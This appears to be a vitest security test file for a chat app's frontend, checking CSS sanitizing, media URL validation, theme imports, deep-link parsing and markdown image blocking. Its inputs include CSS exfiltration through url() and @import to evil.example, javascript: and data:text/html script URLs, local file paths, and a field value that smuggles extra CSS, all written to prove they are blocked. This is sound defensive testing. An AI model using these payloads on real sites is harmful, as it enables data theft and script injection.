import { readFileSync } from 'node:fs';
import { resolve } from 'node:path';
import { describe, expect, it } from 'vitest';
import { sanitizeCss, sanitizeHexColor, validateMediaUrl } from './css-sanitizer';
import { importThemeJson } from './theme-apply';
import { parseDeepLink } from './deeplink';
import { renderMarkdown } from './markdown';

describe('Phase 1 P0-9 frontend security hardening', () => {
  it('blocks @import bypasses, external url() exfiltration, and backslash escapes in CSS', () => {
    const noSpaceImport = sanitizeCss('@import"https://evil.example/a.css"; :root{--a:1;}');
    expect(noSpaceImport.safe.toLowerCase()).not.toContain('@import');
    expect(noSpaceImport.isValid).toBe(false);

    const eofImport = sanitizeCss('@import url("https://evil.example/a.css")');
    expect(eofImport.safe.toLowerCase()).not.toContain('@import');

    const exfil = sanitizeCss('input[value^="a"] { background: url("https://evil.example/leak"); }');
    expect(exfil.safe).not.toContain('evil.example');
    expect(exfil.safe).toContain('none');

    const backslash = sanitizeCss('body { background: url(data:image/png;base64,abc\\); }');
    expect(backslash.safe).toContain('none');

    const safeDataImg = sanitizeCss('body { background: url(data:image/png;base64,iVBORw0KGgo=); }');
    expect(safeDataImg.safe).toContain('url("data:image/png;base64,iVBORw0KGgo=")');
    expect(safeDataImg.isValid).toBe(true);
  });

  it('validates media URLs and theme JSON imports strictly', () => {
    expect(validateMediaUrl('https://cdn.example.com/bg.webp').isValid).toBe(true);
    expect(validateMediaUrl('data:image/png;base64,AAAA').isValid).toBe(true);
    expect(validateMediaUrl('file:///C:/Users/alice/secret.png').isValid).toBe(false);
    expect(validateMediaUrl('data:text/html,<script>alert(1)</script>').isValid).toBe(false);
    expect(validateMediaUrl('javascript:alert(1)').isValid).toBe(false);

    expect(sanitizeHexColor('#10b981')).toBe('#10b981');
    expect(sanitizeHexColor('#fff;position:fixed;inset:0')).toBeNull();
    expect(sanitizeHexColor('url(https://evil.example/x)')).toBeNull();

    const imported = importThemeJson(
      JSON.stringify({
        name: 'Evil Theme',
        customCss: '@import"https://evil.example/x.css"',
        customBgImage: 'file:///C:/Windows/win.ini',
        customBgVideo: 'data:text/html,<script>1</script>',
        accentColor: '#fff;background:url(https://evil.example/p)',
      }),
    );
    expect(imported.data).not.toBeNull();
    expect(imported.data!.customCss).not.toContain('@import');
    expect(imported.data!.customBgImage).toBe('');
    expect(imported.data!.customBgVideo).toBe('');
    expect(imported.data!.accentColor).toBeNull();
  });

  it('hardens deep-link parsing against third-party ?code=, deep recursion, and bad URI encoding', () => {
    expect(parseDeepLink('https://evil.example/login?code=OAUTH123')).toEqual({
      kind: 'unknown',
      raw: 'https://evil.example/login?code=OAUTH123',
    });

    // Self-referential / excessive recursion must terminate cleanly without stack overflow.
    const deep =
      'ldchat://open?uri=' +
      encodeURIComponent(
        'ldchat://open?uri=' +
          encodeURIComponent(
            'ldchat://open?uri=' + encodeURIComponent('ldchat://invite/DEEP'),
          ),
      );
    expect(parseDeepLink(deep).kind).toBe('unknown');

    // Malformed percent-encoding must not throw URIError.
    expect(() => parseDeepLink('ldchat://invite/%E0%A4%A')).not.toThrow();

    // Legitimate app deep-links still parse properly.
    expect(parseDeepLink('ldchat://invite/ABC123')).toEqual({ kind: 'invite', code: 'ABC123' });
    expect(parseDeepLink('https://ttmadethat.shop/invite/XYZ789')).toEqual({
      kind: 'invite',
      code: 'XYZ789',
    });
  });

  it('prevents passive IP leaks from untrusted markdown images while keeping trusted GIF CDNs inline', () => {
    const trackerHtml = renderMarkdown('![pixel](https://attacker.example/track.png)');
    expect(trackerHtml).not.toContain('<img');
    expect(trackerHtml).toContain('data-external-url="https://attacker.example/track.png"');

    const giphyHtml = renderMarkdown('![gif](https://media.giphy.com/media/abc/giphy.gif)');
    expect(giphyHtml).toContain('<img');
    expect(giphyHtml).toContain('https://media.giphy.com/media/abc/giphy.gif');
  });

  it('enforces LinkGuard loading/dangerous guards, bot authorUrl routing, and verified voice broadcasts', () => {
    const linkGuardSrc = readFileSync(resolve(process.cwd(), 'src/lib/stores/linkGuard.ts'), 'utf8');
    expect(linkGuardSrc).toContain("if (!s.open || !s.url || s.loading || !s.verdict || s.verdict.level === 'dangerous') return;");

    const modalSrc = readFileSync(resolve(process.cwd(), 'src/lib/components/ui/LinkGuardModal.svelte'), 'utf8');
    expect(modalSrc).toContain('disabled={scanPending}');

    const msgSrc = readFileSync(resolve(process.cwd(), 'src/lib/components/chat/MessageItem.svelte'), 'utf8');
    expect(msgSrc).toContain('linkGuardStore.request(botEmbed.authorUrl)');
    expect(msgSrc).toContain('sanitizeHexColor(resolvedAuthor.roleColor)');

    const layoutSrc = readFileSync(resolve(process.cwd(), 'src/routes/+layout.svelte'), 'utf8');
    expect(layoutSrc).toContain('if (p._verified !== true) return;');
  });
});
